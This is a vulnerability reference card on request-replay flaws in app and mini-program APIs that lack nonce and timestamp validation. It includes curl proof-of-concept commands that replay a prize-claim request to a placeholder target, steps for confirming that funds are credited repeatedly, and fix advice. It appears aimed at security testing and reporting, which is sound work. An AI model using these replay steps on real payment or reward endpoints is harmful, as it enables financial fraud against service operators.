---
title: API without nonce / timestamp → request replay (top-up, prize claim, betting)
cve: none (implementation flaw)
severity: high
cvss: 8.2
product: in-house App/mini-program API
versions: any
ports: 80, 443
keywords: replay, nonce, timestamp, signature, idempotency
entry: top-up/prize claim/betting endpoints lack nonce validation
verified: false
sources: compiled from public sources (implementation flaw class, no CVE)
---

## Fingerprint

- Request headers contain only `sign`/`timestamp`, no `nonce`; or the server does not validate the timestamp window;
- Sending the same request twice succeeds both times.

## Preconditions

- Ability to capture traffic (App/mini-program); an endpoint that produces a change in funds/entitlements.

## PoC

```bash
# 1) Replay once as-is (without changing any field)
curl -s -X POST https://target/api/lottery/claim -H 'Content-Type: application/json' \
  -H 'X-Sign: <sign>' -d '{"actId":1,"uid":1001}' -o /tmp/r1.json -w '%{http_code}\n'
curl -s -X POST https://target/api/lottery/claim -H 'Content-Type: application/json' \
  -H 'X-Sign: <sign>' -d '{"actId":1,"uid":1001}' -o /tmp/r2.json -w '%{http_code}\n'
diff /tmp/r1.json /tmp/r2.json && echo "both succeeded = replayable"

# 2) Change timestamp to an old value, see whether the server validates the window
curl -s -X POST https://target/api/lottery/claim -H 'X-Sign: <sign>' \
  -H 'X-Timestamp: 1700000000' -d '{"actId":1,"uid":1001}' -w '%{http_code}\n'
# Verdict: old timestamp still returns 200 = missing time window validation
```

## Exploitation Steps

1. First replay as-is (most reliable), check whether funds are credited repeatedly;
2. Then try an old timestamp / setting nonce to empty;
3. A hit means "infinitely replayable" — financial impact, write up the impact clearly;
4. Evidence: the two responses + balance change.

## Fix and Mitigation

- Server maintains a nonce cache (one-time) + timestamp ±5 minute window;
- Idempotency key (bizId) deduplication for financial requests.

## References

- OWASP API Security; CWE-294.
